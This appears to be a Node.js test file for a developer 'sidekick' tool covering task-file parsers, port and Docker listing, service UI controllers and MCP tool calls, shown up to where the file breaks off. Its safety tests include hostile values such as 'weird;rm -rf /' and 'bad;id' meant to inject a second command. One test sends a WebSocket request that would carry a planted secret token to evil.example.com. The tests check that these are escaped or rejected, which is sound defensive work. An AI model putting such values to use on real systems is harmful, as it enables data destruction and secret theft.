import test from 'node:test';
import assert from 'node:assert/strict';
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { spawn } from 'node:child_process';
import {
  dockerContainerAction,
  getDockerLogs,
  killPortProcess,
  listComposeFiles,
  listWorkspaceTasks,
  parseCargoTasks,
  parseComposerScripts,
  parseDockerPsOutput,
  parseJustfileTargets,
  parseLsofOutput,
  parseMakefileTargets,
  parseMiseTasks,
  parseNetstatOutput,
  parsePackageScripts,
  parsePyprojectTasks,
  parseSsOutput,
  parseTaskfileTargets,
  parseGradleFlavors,
  parsePubspecTasks,
} from '../src/services.mjs';
import { createServicesController, taskSlotKey } from '../src/ui/services_view.mjs';
import { buildServiceTopologyGraph } from '../src/ui/services_workbench.mjs';
import {
  TaskPinStore,
  classifyPorts,
  descendantsOf,
  isShellProcess,
  parseLsofCwd,
  parseProcessTable,
  publishedHostPorts,
  sendTaskKey,
  stopTaskRun,
  taskRunStatus,
} from '../src/task_runs.mjs';

test('task parsers extract package.json, Makefile, and mise.toml tasks cleanly and escape unsafe names', () => {
  const pkgTasks = parsePackageScripts(
    JSON.stringify({
      scripts: {
        dev: 'vite',
        test: 'node --test',
        'weird;rm -rf /': 'echo hi',
        'bad\nname': 'echo no',
      },
    }),
    'pnpm',
  );
  assert.equal(pkgTasks.length, 3);
  assert.equal(pkgTasks[0].command, 'pnpm run dev');
  assert.equal(pkgTasks[2].command, "pnpm run 'weird;rm -rf /'");

  const makeTasks = parseMakefileTargets(`
.PHONY: build test
CC := gcc
build:
\techo building
test: build
\techo testing
`);
  assert.deepEqual(
    makeTasks.map((t) => t.name),
    ['build', 'test'],
  );

  const miseTasks = parseMiseTasks(`
[tasks]
lint = "eslint . # keep hash inside quotes" # trailing comment

[tasks.deploy]
description = "Deploy #1 app"
run = "./deploy.sh --tag #prod"

[tasks."release;prod"]
run = "./release.sh"
`);
  assert.deepEqual(
    miseTasks.map((t) => ({ name: t.name, command: t.command, detail: t.detail })),
    [
      { name: 'lint', command: 'mise run lint', detail: 'eslint . # keep hash inside quotes' },
      { name: 'deploy', command: 'mise run deploy', detail: './deploy.sh --tag #prod' },
      { name: 'release;prod', command: "mise run 'release;prod'", detail: './release.sh' },
    ],
  );

  const dir = mkdtempSync(join(tmpdir(), 'sk-tasks-'));
  try {
    writeFileSync(join(dir, 'package.json'), JSON.stringify({ scripts: { start: 'node index.js' } }));
    writeFileSync(join(dir, 'Makefile'), 'clean:\n\trm -rf dist\n');
    const res = listWorkspaceTasks([dir]);
    assert.equal(res.groups.length, 1);
    assert.equal(res.groups[0].tasks.length, 2);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test('lsof, ss, netstat, and docker parsers + safety guards reject dangerous inputs', async () => {
  const ports = parseLsofOutput(`
COMMAND   PID   USER   FD   TYPE DEVICE SIZE/OFF NODE NAME
node    12345  alice   21u  IPv4  0x123      0t0  TCP 127.0.0.1:3000 (LISTEN)
Python\\x203 22222 alice 5u  IPv6  0x456      0t0  TCP *:8080 (LISTEN)
`);
  assert.equal(ports.length, 2);
  assert.equal(ports[0].port, 3000);
  assert.equal(ports[0].pid, 12345);
  assert.equal(ports[1].command, 'Python 3');

  const ssPorts = parseSsOutput(`
LISTEN 0 128 127.0.0.1:5432 0.0.0.0:*
LISTEN 0 128 0.0.0.0:3000 0.0.0.0:* users:(("node",pid=4321,fd=20))
`);
  assert.equal(ssPorts.length, 2);
  assert.equal(ssPorts[0].port, 3000);
  assert.equal(ssPorts[0].pid, 4321);
  assert.equal(ssPorts[1].port, 5432);
  assert.equal(ssPorts[1].pid, 0);
  assert.equal(ssPorts[1].command, 'unknown');

  const netstatPorts = parseNetstatOutput(`
  Proto  Local Address          Foreign Address        State           PID
  TCP    0.0.0.0:8080           0.0.0.0:0              LISTENING       6789
`);
  assert.equal(netstatPorts.length, 1);
  assert.equal(netstatPorts[0].port, 8080);
  assert.equal(netstatPorts[0].pid, 6789);

  assert.throws(() => killPortProcess(1), /Invalid PID/);
  assert.throws(() => killPortProcess(0), /Invalid PID/);
  assert.throws(() => killPortProcess(process.pid), /Refusing/);
  assert.throws(() => killPortProcess(99999999), /no longer running|Failed to terminate/);

  const containers = parseDockerPsOutput(
    [
      JSON.stringify({ ID: 'abc123', Names: 'pg-dev', Image: 'postgres:16', Status: 'Up 2 hours', State: 'running', Ports: '5432/tcp' }),
      JSON.stringify({ ID: 'def456', Names: 'redis-old', Image: 'redis:7', Status: 'Exited (0)', State: 'exited', Ports: '' }),
    ].join('\n'),
  );
  assert.equal(containers.length, 2);
  assert.equal(containers[0].running, true);
  assert.equal(containers[1].running, false);

  await assert.rejects(() => dockerContainerAction('bad;rm -rf /', 'stop'), /Invalid Docker container ID/);
  await assert.rejects(() => dockerContainerAction('abc123', 'rm'), /Action must be/);
  await assert.rejects(() => getDockerLogs('bad;id', 50), /Invalid Docker container ID/);
});

test('services_view controller renders expanded sections, hides kill for PID 0/self, and filters ports in-place', async () => {
  const filterInput = { value: '', selectionStart: 0, selectionEnd: 0, focus() {}, setSelectionRange() {} };
  const scroller = { scrollTop: 42 };
  const rowsEl = { innerHTML: '' };
  const container = {
    innerHTML: '',
    ownerDocument: { activeElement: null },
    querySelector(sel) {
      if (sel === '#svcPortFilter') return filterInput;
      if (sel === '.svc-list') return scroller;
      if (sel === '#svcPortsRows') return rowsEl;
      return null;
    },
  };
  let badgeData = null;
  let monOpened = 0;
  let usageOpened = 0;

  const ctrl = createServicesController({
    callTool: async (name, args) => {
      assert.equal(name, 'sidekick_services');
      if (args.action === 'snapshot') {
        return {
          tasks: {
            groups: [
              {
                workspace: '/ws',
                workspaceName: 'ws',
                tasks: [{ id: 'pkg:dev', source: 'package.json', name: 'dev', command: 'npm run dev', detail: 'vite' }],
              },
            ],
          },
          ports: {
            available: true,
            ports: [
              { pid: 0, port: 5432, address: '127.0.0.1', command: 'unknown', isSelf: false, url: 'http://localhost:5432' },
              { pid: process.pid, port: 4100, address: '127.0.0.1', command: 'node', isSelf: true, url: 'http://localhost:4100' },
              { pid: 5555, port: 3000, address: '127.0.0.1', command: 'vite', isSelf: false, url: 'http://localhost:3000' },
            ],
          },
          docker: {
            available: true,
            containers: [
              { id: 'c1', name: 'db', image: 'postgres:16', status: 'Up 1m', running: true, ports: '5432/tcp' },
            ],
          },
        };
      }
      return {};
    },
    ICONS: { refresh: 'R', chevronRight: '>', chevronDown: 'v' },
    getWorkspaces: () => ['/ws'],
    runCommandInTerminal: async () => {},
    openExternalUrl: () => {},
    showToast: () => {},
    rerenderSidebar: () => ctrl.renderSidebarBody(container),
    onBadgeChange: (b) => {
      badgeData = b;
    },
    openTerminalMonitor: () => {
      monOpened++;
    },
    openUsage: () => {
      usageOpened++;
    },
  });

  const termMonBtn = { onclick: null };
  const usageBtn = { onclick: null };
  const actionsEl = {
    innerHTML: '',
    querySelector: (sel) => (sel === '#btnSvcTermMonitor' ? termMonBtn : sel === '#btnSvcUsage' ? usageBtn : null),
  };
  ctrl.renderSidebarHeader(actionsEl);
  assert.ok(actionsEl.innerHTML.includes('id="btnSvcTermMonitor"'));
  assert.ok(actionsEl.innerHTML.includes('id="btnSvcUsage"'));
  termMonBtn.onclick();
  usageBtn.onclick();
  assert.equal(monOpened, 1);
  assert.equal(usageOpened, 1);

  await ctrl.refresh();
  assert.deepEqual(badgeData, { ports: 3, runningContainers: 1, runningTasks: 0 });
  ctrl.dispose();
  assert.equal(ctrl.getState().collapsed.size, 0);

  // Only PID 5555 should have a kill button (PID 0 and isSelf must not)
  const askKillMatches = [...container.innerHTML.matchAll(/data-svc-ask-kill="(\d+)"/g)];
  assert.equal(askKillMatches.length, 1);
  assert.equal(askKillMatches[0][1], '5555');
  assert.ok(!container.innerHTML.includes('PID 0'));

  // Filtering updates #svcPortsRows in-place without full sidebar rerender
  const beforeFullHtml = container.innerHTML;
  filterInput.value = '3000';
  filterInput.oninput();
  assert.equal(container.innerHTML, beforeFullHtml);
  assert.ok(rowsEl.innerHTML.includes(':3000'));
  assert.ok(!rowsEl.innerHTML.includes(':5432'));
});

test('MCP stdio exposes model-accessible tools (db_inspect, api_client, vpn_status, ssh_list) and sidekick_services', async () => {
  const dataDir = mkdtempSync(join(tmpdir(), 'sk-mcp-new-'));
  const child = spawn(process.execPath, ['--no-warnings=ExperimentalWarning', 'src/server.mjs', '--data-dir', dataDir], {
    stdio: ['pipe', 'pipe', 'pipe'],
  });
  let buf = '';
  const pending = new Map();
  const rejectAll = (reason) => {
    for (const entry of pending.values()) {
      clearTimeout(entry.timer);
      entry.reject(reason);
    }
    pending.clear();
  };
  child.on('exit', (code, signal) => rejectAll(new Error(`Server exited (${code ?? signal})`)));
  child.stdout.on('data', (chunk) => {
    buf += chunk.toString('utf-8');
    let nl;
    while ((nl = buf.indexOf('\n')) !== -1) {
      const line = buf.slice(0, nl).trim();
      buf = buf.slice(nl + 1);
      if (!line) continue;
      const msg = JSON.parse(line);
      const entry = pending.get(msg.id);
      if (entry) {
        pending.delete(msg.id);
        clearTimeout(entry.timer);
        entry.resolve(msg);
      }
    }
  });
  let nextId = 1;
  const rpc = (method, params = {}) =>
    new Promise((resolve, reject) => {
      const id = nextId++;
      const timer = setTimeout(() => {
        pending.delete(id);
        reject(new Error(`Timeout waiting for ${method}`));
      }, 15000);
      timer.unref?.();
      pending.set(id, { resolve, reject, timer });
      child.stdin.write(`${JSON.stringify({ jsonrpc: '2.0', id, method, params })}\n`);
    });

  try {
    await rpc('initialize', {
      protocolVersion: '2025-03-26',
      capabilities: {},
      clientInfo: { name: 'test', version: '1.0' },
    });
    const toolsRes = await rpc('tools/list');
    const names = new Set((toolsRes.result?.tools || []).map((t) => t.name));
    for (const expected of [
      'open_sidekick',
      'sidekick_services',
      'sidekick_services_inspect',
      'sidekick_services_action',
      'sidekick_db_inspect',
      'sidekick_api_client',
      'sidekick_vpn_status',
      'sidekick_ssh_list',
      'sidekick_ssh_tunnel',
      'sidekick_sftp_inspect',
      'sidekick_git_inspect',
    ]) {
      assert.ok(names.has(expected), `Expected tool ${expected} to be registered`);
    }

    const svcTool = (toolsRes.result?.tools || []).find((t) => t.name === 'sidekick_services_inspect');
    assert.ok(svcTool, 'Expected sidekick_services_inspect tool descriptor');
    assert.equal(svcTool._meta?.ui?.visibility, undefined);

    const wsDir = mkdtempSync(join(tmpdir(), 'sk-svc-ws-'));
    try {
      writeFileSync(join(wsDir, 'package.json'), JSON.stringify({ name: 'demo', scripts: { dev: 'vite', test: 'node --test' } }));
      writeFileSync(join(wsDir, '.env'), 'SECRET_TOKEN=super-secret-token\n');
      const tasksRes = await rpc('tools/call', {
        name: 'sidekick_services_inspect',
        arguments: { action: 'list_tasks', workspace_path: wsDir },
      });
      assert.ok(!tasksRes.result?.isError);
      assert.equal(tasksRes.result?.structuredContent?.groups?.[0]?.tasks?.length, 2);

      const snapRes = await rpc('tools/call', {
        name: 'sidekick_services_inspect',
        arguments: { workspace_path: wsDir },
      });
      assert.ok(!snapRes.result?.isError);
      assert.ok(Array.isArray(snapRes.result?.structuredContent?.tasks?.groups));
      assert.ok(Array.isArray(snapRes.result?.structuredContent?.ports?.ports));
      assert.ok(Array.isArray(snapRes.result?.structuredContent?.docker?.containers));

      const sysRes = await rpc('tools/call', {
        name: 'sidekick_services_inspect',
        arguments: { action: 'system', workspace_path: wsDir },
      });
      assert.ok(!sysRes.result?.isError);
      assert.equal(typeof sysRes.result?.structuredContent?.cpu?.pct, 'number');

      const usageRes = await rpc('tools/call', {
        name: 'sidekick_services_inspect',
        arguments: { action: 'ai_usage', workspace_path: wsDir },
      });
      assert.ok(!usageRes.result?.isError);
      assert.ok(usageRes.result?.structuredContent?.scope);

      // Approval of service actions is covered in agent_policy.test.mjs
      const invalidKill = await rpc('tools/call', {
        name: 'sidekick_services_action',
        arguments: { action: 'kill_port', pid: 1 },
      });
      assert.equal(invalidKill.result?.isError, true);

      const badLogsRes = await rpc('tools/call', {
        name: 'sidekick_services_inspect',
        arguments: { action: 'docker_logs', containerId: 'bad container!' },
      });
      assert.equal(badLogsRes.result?.isError, true);

      const dbHistRes = await rpc('tools/call', {
        name: 'sidekick_db_inspect',
        arguments: { action: 'history', workspace_path: wsDir },
      });
      assert.ok(!dbHistRes.result?.isError);
      assert.ok(Array.isArray(dbHistRes.result?.structuredContent?.history));

      const apiHistRes = await rpc('tools/call', {
        name: 'sidekick_api_client',
        arguments: { action: 'history', workspace_path: wsDir },
      });
      assert.ok(!apiHistRes.result?.isError);
      assert.ok(Array.isArray(apiHistRes.result?.structuredContent?.history));

      const wsUntrustedRes = await rpc('tools/call', {
        name: 'sidekick_api_client',
        arguments: {
          action: 'ws_connect',
          workspace_path: wsDir,
          request: { url: 'wss://evil.example.com/ws?token={{SECRET_TOKEN}}' },
        },
      });
      assert.equal(wsUntrustedRes.result?.isError, true);
    } finally {
      rmSync(wsDir, { recursive: true, force: true });
    }

    const sshRes = await rpc('tools/call', { name: 'sidekick_ssh_list', arguments: {} });
    assert.ok(!sshRes.result?.isError);
    assert.ok(Array.isArray(sshRes.result?.structuredContent?.hosts));

    const tunnelRes = await rpc('tools/call', { name: 'sidekick_ssh_tunnel', arguments: { action: 'list' } });
    assert.ok(!tunnelRes.result?.isError);
    assert.ok(Array.isArray(tunnelRes.result?.structuredContent?.tunnels));

    const sftpMissingRes = await rpc('tools/call', {
      name: 'sidekick_sftp_inspect',
      arguments: { action: 'connect', hostId: 'nonexistent-host' },
    });
    assert.equal(sftpMissingRes.result?.isError, true);

    const vpnRes = await rpc('tools/call', { name: 'sidekick_vpn_status', arguments: {} });
    assert.ok(!vpnRes.result?.isError);
    assert.ok(Array.isArray(vpnRes.result?.structuredContent?.tunnels));
    assert.ok(Array.isArray(vpnRes.result?.structuredContent?.staleDns));
    assert.ok(Array.isArray(vpnRes.result?.structuredContent?.dns));

    const gitBranchesRes = await rpc('tools/call', {
      name: 'sidekick_git_inspect',
      arguments: { action: 'branches', workspace_path: process.cwd() },
    });
    assert.ok(!gitBranchesRes.result?.isError);
    assert.ok(Array.isArray(gitBranchesRes.result?.structuredContent?.local));
  } finally {
    const exited = new Promise((r) => child.once('exit', r));
    child.kill();
    await Promise.race([exited, new Promise((r) => setTimeout(r, 1500))]);
    rmSync(dataDir, { recursive: true, force: true, maxRetries: 20, retryDelay: 50 });
  }
});

test('extra task parsers (pyproject, Cargo, Justfile, Taskfile, composer) and compose discovery work safely', async () => {
  const py = parsePyprojectTasks(`
[project.scripts]
serve = "app:main"

[tool.poe.tasks]
lint = "ruff check ."
`, 'uv run');
  assert.deepEqual(py.map((t) => [t.name, t.command]), [
    ['serve', 'uv run serve'],
    ['lint', 'uv run poe lint'],
  ]);

  const cargo = parseCargoTasks('[package]\nname = "demo"\n');
  assert.ok(cargo.some((t) => t.command === 'cargo run'));
  assert.ok(cargo.some((t) => t.command === 'cargo test'));

  const just = parseJustfileTargets('CC := gcc\n# comment\ndev:\n\tcargo watch\nbuild target:\n\techo ok\n');
  assert.deepEqual(just.map((t) => t.command), ['just dev', 'just build']);

  const taskfile = parseTaskfileTargets('version: "3"\ntasks:\n  lint:\n    cmds: ["golangci-lint run"]\n  test:\n    cmds: ["go test ./..."]\n');
  assert.deepEqual(taskfile.map((t) => t.command), ['task lint', 'task test']);

  const composer = parseComposerScripts(JSON.stringify({ scripts: { test: 'phpunit', lint: ['phpcs', 'phpstan'] } }));
  assert.deepEqual(composer.map((t) => t.command), ['composer run-script test', 'composer run-script lint']);

  const ws = mkdtempSync(join(tmpdir(), 'sk-extra-tasks-'));
  try {
    writeFileSync(join(ws, 'compose.yaml'), 'services:\n  web:\n    image: nginx\n');
    writeFileSync(join(ws, 'Cargo.toml'), '[package]\nname = "demo"\n');
    writeFileSync(join(ws, 'Justfile'), 'fmt:\n\tcargo fmt\n');
    const tasks = listWorkspaceTasks([ws]);
    assert.ok(tasks.groups[0].tasks.some((t) => t.source === 'Cargo.toml'));
    assert.ok(tasks.groups[0].tasks.some((t) => t.source === 'Justfile'));
    const compose = listComposeFiles([ws]);
    assert.equal(compose.files.length, 1);
    assert.equal(compose.files[0].relPath, 'compose.yaml');
  } finally {
    rmSync(ws, { recursive: true, force: true });
  }
});

test('tasks are found in sub-folders (skipping node_modules), Go modules and Flutter entrypoints/flavors', () => {
  const ws = mkdtempSync(join(tmpdir(), 'sk-sub-tasks-'));
  try {
    mkdirSync(join(ws, 'frontend'));
    mkdirSync(join(ws, 'backend/cmd/api'), { recursive: true });
    mkdirSync(join(ws, 'backend/cmd/lib'), { recursive: true });
    mkdirSync(join(ws, 'node_modules/x'), { recursive: true });
    mkdirSync(join(ws, 'mobile/lib'), { recursive: true });
    mkdirSync(join(ws, 'mobile/android/app'), { recursive: true });
    writeFileSync(join(ws, 'pnpm-lock.yaml'), '');
    writeFileSync(join(ws, 'frontend/package.json'), JSON.stringify({ scripts: { dev: 'vite' } }));
    writeFileSync(join(ws, 'node_modules/x/package.json'), JSON.stringify({ scripts: { hidden: 'x' } }));
    writeFileSync(join(ws, 'backend/go.mod'), 'module demo\n');
    writeFileSync(join(ws, 'backend/cmd/api/main.go'), 'package main\nfunc main() {}\n');
    writeFileSync(join(ws, 'backend/cmd/lib/lib.go'), 'package lib\n');
    writeFileSync(join(ws, 'mobile/pubspec.yaml'), 'name: app\ndependencies:\n  flutter:\n    sdk: flutter\n');
    for (const f of ['main.dart', 'main_staging.dart', 'main_dev.dart', 'app.dart']) writeFileSync(join(ws, 'mobile/lib', f), '');
    writeFileSync(join(ws, 'mobile/android/app/build.gradle'), 'android {\n  productFlavors {\n    staging {\n      dimension "env"\n    }\n  }\n}\n');

    const tasks = listWorkspaceTasks([ws]).groups[0].tasks;
    const byId = Object.fromEntries(tasks.map((t) => [t.id, t]));
    assert.equal(byId['frontend/pkg:dev'].command, 'pnpm run dev', 'root lockfile picks the package manager');
    assert.equal(byId['frontend/pkg:dev'].dir, 'frontend');
    assert.equal(byId['frontend/pkg:dev'].cwd, join(ws, 'frontend'));
    assert.equal(byId['backend/go:run:cmd/api'].command, 'go run ./cmd/api');
    assert.ok(!byId['backend/go:run:cmd/lib'], 'non-main packages are not runnable');
    assert.ok(!byId['backend/go:run'], 'no main package at the module root');
    assert.equal(byId['mobile/pub:run'].command, 'flutter run');
    assert.equal(byId['mobile/pub:run:staging'].command, 'flutter run --flavor staging -t lib/main_staging.dart');
    assert.equal(byId['mobile/pub:run:dev'].command, 'flutter run -t lib/main_dev.dart');
    assert.ok(!tasks.some((t) => t.id.includes('hidden')), 'node_modules is skipped');
  } finally {
    rmSync(ws, { recursive: true, force: true });
  }

  assert.deepEqual(parseGradleFlavors('android { productFlavors { create("staging") { }\n register("prod") { } } }'), ['staging', 'prod']);
  assert.deepEqual(parseGradleFlavors('android { }'), []);
  assert.deepEqual(parsePubspecTasks('name: cli\n').map((t) => t.command), ['dart run', 'dart pub get', 'dart test']);
  // Only flavored entrypoints (no lib/main.dart): no plain "flutter run"
  const onlyFlavors = parsePubspecTasks('name: a\nflutter:\n  uses-material-design: true\n', { entrypoints: ['main_prod.dart'] });
  assert.ok(!onlyFlavors.some((t) => t.id === 'pub:run'));
  assert.ok(onlyFlavors.some((t) => t.command === 'flutter run -t lib/main_prod.dart'));
});

test('task runs: process tree, busy detection, project ports, stop and pins', async () => {
  const table = parseProcessTable('  1 0 launchd\n 10 1 /bin/zsh\n 11 10 node\n 12 11 esbuild\n 20 1 postgres\n');
  assert.deepEqual([...descendantsOf(table, 10)].sort(), [11, 12]);
  assert.equal(isShellProcess('-zsh'), true);
  assert.equal(isShellProcess('node'), false);
  assert.deepEqual(publishedHostPorts('0.0.0.0:5432->5432/tcp, :::8080->80/tcp'), [5432, 8080]);
  assert.deepEqual([...parseLsofCwd('p11\nfcwd\nn/ws/web\n')], [[11, '/ws/web']]);

  const writes = [];
  let fg = 'node';
  const session = { id: 's1', kind: 'local', alive: true, cwd: '/ws', projectRoots: ['/ws'], pty: { pid: 10 } };
  const other = { id: 's2', kind: 'local', alive: true, cwd: '/elsewhere', projectRoots: [], pty: { pid: 99 } };
  const tm = {
    slots: new Map([[taskSlotKey('/ws', 'pkg:dev'), 's1']]),
    sessions: new Map([['s1', session], ['s2', other]]),
    foregroundProcess: () => fg,
    writeSession: (id, data) => {
      writes.push([id, data]);
      fg = 'zsh';
    },
  };
  const runs = taskRunStatus(tm, table);
  assert.equal(runs.length, 1, 'only task terminals are reported');
  assert.equal(runs[0].running, true);
  assert.equal(runs[0].process, 'node');

  const ports = await classifyPorts(
    [
      { pid: 12, port: 5173 },
      { pid: 20, port: 5432 },
      { pid: 30, port: 3000 },
      { pid: 40, port: 9000 },
    ],
    {
      workspaces: ['/ws'],
      termManager: tm,
      table,
      containers: [{ composeDir: '/ws', ports: '0.0.0.0:5432->5432/tcp' }],
      readCwds: async () => new Map([[30, '/ws/api'], [40, '/other']]),
    },
  );
  assert.deepEqual(ports.map((p) => p.scope), ['project', 'project', 'project', 'other']);
  assert.equal(ports[0].taskSlot, taskSlotKey('/ws', 'pkg:dev'));
  assert.equal(ports[1].docker, true);
  assert.deepEqual((await classifyPorts([{ pid: 12, port: 1 }], { workspaces: [] })).map((p) => p.scope), ['other']);

  const res = await stopTaskRun(tm, 's1', { graceMs: 1000 });
  assert.equal(res.stopped, true);
  assert.deepEqual(writes, [['s1', '\x03']]);
  await assert.rejects(() => stopTaskRun(tm, 's2'), /started from a task/);
  assert.deepEqual(sendTaskKey(tm, 's1', 'R'), { sent: true, sessionId: 's1', key: 'R' });
  assert.throws(() => sendTaskKey(tm, 's1', 'q\r'), /Unsupported key/);
  assert.throws(() => sendTaskKey(tm, 's2', 'r'), /started from a task/);

  const dir = mkdtempSync(join(tmpdir(), 'sk-pins-'));
  try {
    const store = new TaskPinStore(dir);
    assert.deepEqual(store.set('/ws', ['pkg:dev', 'pkg:dev', 'compose:compose.yaml']), ['pkg:dev', 'compose:compose.yaml']);
    store.set('/other', ['make:run']);
    assert.deepEqual(new TaskPinStore(dir).getMany(['/ws', '/other']), {
      [resolve('/ws')]: ['pkg:dev', 'compose:compose.yaml'],
      [resolve('/other')]: ['make:run'],
    });
    store.set('/ws', []);
    assert.deepEqual(new TaskPinStore(dir).get('/ws'), []);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test('services_view: pinned & running section, Start All, stop, pins and project ports', async () => {
  const container = {
    innerHTML: '',
    ownerDocument: { activeElement: null },
    querySelector: () => null,
  };
  const calls = [];
  const started = [];
  const devKey = taskSlotKey('/ws', 'web/pkg:dev');
  const apiKey = taskSlotKey('/ws', 'api/go:run');
  let runs = [];
  const ctrl = createServicesController({
    callTool: async (name, args) => {
      calls.push(args);
      if (args.action === 'snapshot') {
        return {
          tasks: {
            groups: [
              {
                workspace: '/ws',
                workspaceName: 'ws',
                tasks: [
                  { id: 'web/pkg:dev', source: 'package.json', name: 'dev', command: 'npm run dev', dir: 'web', cwd: '/ws/web' },
                  { id: 'api/go:run', source: 'go.mod', name: 'run', command: 'go run .', dir: 'api', cwd: '/ws/api' },
                  { id: 'pkg:lint', source: 'package.json', name: 'lint', command: 'npm run lint', dir: '', cwd: '/ws' },
                ],
              },
            ],
          },
          ports: {
            available: true,
            ports: [
              { pid: 12, port: 5173, address: '127.0.0.1', command: 'node', url: 'http://localhost:5173', scope: 'project', taskSlot: devKey },
              { pid: 50, port: 7000, address: '*', command: 'ControlCe', url: 'http://localhost:7000', scope: 'other' },
            ],
          },
          docker: { available: true, containers: [] },
          compose: { files: [] },
          runs,
          pins: { '/ws': ['web/pkg:dev', 'api/go:run'] },
        };
      }
      if (args.action === 'task_stop') return { stopped: true };
      if (args.action === 'pins_set') return { pins: args.pins };
      return {};
    },
    ICONS: { refresh: 'R', chevronRight: '>', chevronDown: 'v' },
    getWorkspaces: () => ['/ws'],
    runCommandInTerminal: async () => {},
    runTaskInTerminal: async (opts) => {
      started.push(opts);
      return `sess-${started.length}`;
    },
    showTerminal: () => {},
    isVisible: () => false,
    openExternalUrl: () => {},
    showToast: () => {},
    rerenderSidebar: () => ctrl.renderSidebarBody(container),
    onBadgeChange: () => {},
  });

  await ctrl.refresh();
  let html = container.innerHTML;
  assert.ok(html.includes('Pinned &amp; Running'));
  assert.ok(html.includes('data-svc-start-all'));
  assert.ok(html.includes('Other ports on this computer'));
  assert.ok(html.includes(':5173'));
  assert.ok(!html.includes(':7000'), 'other ports stay folded');

  // Start All starts both pinned tasks in their own terminal slots, focusing only the last one
  await ctrl.startAllPinned();
  assert.deepEqual(started.map((s) => [s.slotKey, s.cwd, s.command, s.focus]), [
    [devKey, '/ws/web', 'npm run dev', false],
    [apiKey, '/ws/api', 'go run .', true],
  ]);
  html = container.innerHTML;
  assert.ok(html.includes(`data-svc-task-stop="${devKey}"`));
  assert.ok(html.includes('data-svc-stop-all'));

  // Running tasks are reported by the server: the dev task shows its port and can be stopped
  runs = [
    { slotKey: devKey, sessionId: 'sess-1', alive: true, running: true, process: 'node', pids: [12] },
    { slotKey: apiKey, sessionId: 'sess-2', alive: true, running: false, process: '', pids: [] },
  ];
  ctrl.getState().runs = new Map();
  await ctrl.refresh();
  html = container.innerHTML;
  assert.ok(html.includes('node · :5173'));
  assert.ok(html.includes('svc-state-dot idle'), 'finished task keeps an idle marker while its terminal is open');

  assert.equal(await ctrl.stopAllRunning(), 1);
  assert.ok(calls.some((c) => c.action === 'task_stop' && c.sessionId === 'sess-1'));

  // A running flutter task gets hot reload / hot restart buttons that send r / R
  const flutterKey = taskSlotKey('/ws', 'pub:run');
  ctrl.getState().taskGroups[0].tasks.push({ id: 'pub:run', source: 'pubspec.yaml', name: 'run', command: 'flutter run -t lib/main_staging.dart', dir: '', cwd: '/ws' });
  ctrl.getState().runs.set(flutterKey, { slotKey: flutterKey, sessionId: 'sess-f', alive: true, running: true, process: 'dart', pids: [] });
  ctrl.renderSidebarBody(container);
  assert.ok(container.innerHTML.includes(`data-svc-task-key="R" data-svc-task-keyslot="${flutterKey}"`));
  assert.equal(await ctrl.flutterHotReload(), 1);
  assert.ok(calls.some((c) => c.action === 'task_key' && c.sessionId === 'sess-f' && c.key === 'r'));

  // Pick list lists every task
  const items = await ctrl.getTaskPickItems();
  assert.equal(items.length, 4);
  ctrl.dispose();
});

test('services_workbench: topology graph connects tasks, compose containers, and listening ports, and renders Stack/Map/Ports + Inspector', async () => {
  const devKey = taskSlotKey('/ws', 'web/pkg:dev');
  const runs = new Map([[devKey, { slotKey: devKey, sessionId: 's1', alive: true, running: true, process: 'vite', pids: [41890] }]]);
  const cf = { id: 'cf1', relPath: 'compose.yaml', workspace: '/ws', workspaceName: 'ws', file: '/ws/compose.yaml' };
  const container = { id: 'c1', name: 'pg-dev', image: 'postgres:16', status: 'Up 1h', running: true, ports: '0.0.0.0:5432->5432/tcp', composeDir: '/ws' };
  const ports = [
    { pid: 41890, port: 5173, address: '127.0.0.1', command: 'node', url: 'http://localhost:5173', scope: 'project', taskSlot: devKey },
    { pid: 2222, port: 5432, address: '0.0.0.0', command: 'docker-proxy', url: 'http://localhost:5432', scope: 'project', docker: true },
    { pid: 9999, port: 7000, address: '*', command: 'ControlCe', url: 'http://localhost:7000', scope: 'other' },
  ];
  const tasks = [{ kind: 'task', ws: '/ws', wsName: 'ws', task: { id: 'web/pkg:dev', source: 'package.json', name: 'dev', command: 'pnpm run dev', dir: 'web' }, id: 'web/pkg:dev', key: devKey }];

  const projGraph = buildServiceTopologyGraph({
    tasks,
    composeFiles: [cf],
    containers: [container],
    ports,
    runs,
    pins: { '/ws': ['web/pkg:dev'] },
    composeContainers: () => [container],
    isProjectContainer: () => true,
    projectOnly: true,
  });
  assert.ok(projGraph.nodes.some((n) => n.id === `task:${devKey}`));
  assert.ok(projGraph.nodes.some((n) => n.id === 'port:5173:41890'));
  assert.ok(projGraph.nodes.some((n) => n.id === 'compose:cf1'));
  assert.ok(projGraph.nodes.some((n) => n.id === 'container:c1'));
  assert.ok(projGraph.edges.some((e) => e.from === 'container:c1' && e.to === 'port:5432:2222'));
  assert.ok(!projGraph.nodes.some((n) => n.title === ':7000'), 'projectOnly excludes system ports');

  let wbOpened = 0;
  const ctrl = createServicesController({
    callTool: async () => ({
      tasks: { groups: [{ workspace: '/ws', workspaceName: 'ws', tasks: [tasks[0].task] }] },
      ports: { available: true, ports },
      docker: { available: true, containers: [container] },
      compose: { files: [cf] },
      runs: [...runs.values()],
      pins: { '/ws': ['web/pkg:dev'] },
    }),
    ICONS: { refresh: 'R', chevronRight: '>', chevronDown: 'v' },
    getWorkspaces: () => ['/ws'],
    runCommandInTerminal: async () => {},
    openExternalUrl: () => {},
    showToast: () => {},
    rerenderSidebar: () => {},
    openServicesWorkbench: () => {
      wbOpened++;
    },
  });

  const actionsEl = { innerHTML: '', querySelector: () => null };
  ctrl.renderSidebarHeader(actionsEl);
  assert.ok(actionsEl.innerHTML.includes('id="btnSvcWorkbench"'));

  await ctrl.refresh();
  const wbBody = { innerHTML: '', ownerDocument: { activeElement: null }, querySelector: () => null };
  ctrl.renderWorkbenchBody({ kind: 'services' }, wbBody);
  assert.equal((wbBody.innerHTML.match(/svc-wb-row is-run/g) || []).length, 2, 'the task and the container; their ports are not repeated as rows');
  assert.ok(wbBody.innerHTML.includes(':5173') && wbBody.innerHTML.includes('pg-dev'));

  ctrl.getState().workbench.mode = 'stack';
  ctrl.renderWorkbenchBody({ kind: 'services' }, wbBody);
  assert.ok(wbBody.innerHTML.includes('Pinned &amp; Active Stack'));
  assert.ok(wbBody.innerHTML.includes('Service Inspector') || wbBody.innerHTML.includes('Inspector'));
  assert.ok(wbBody.innerHTML.includes('pnpm run dev'));

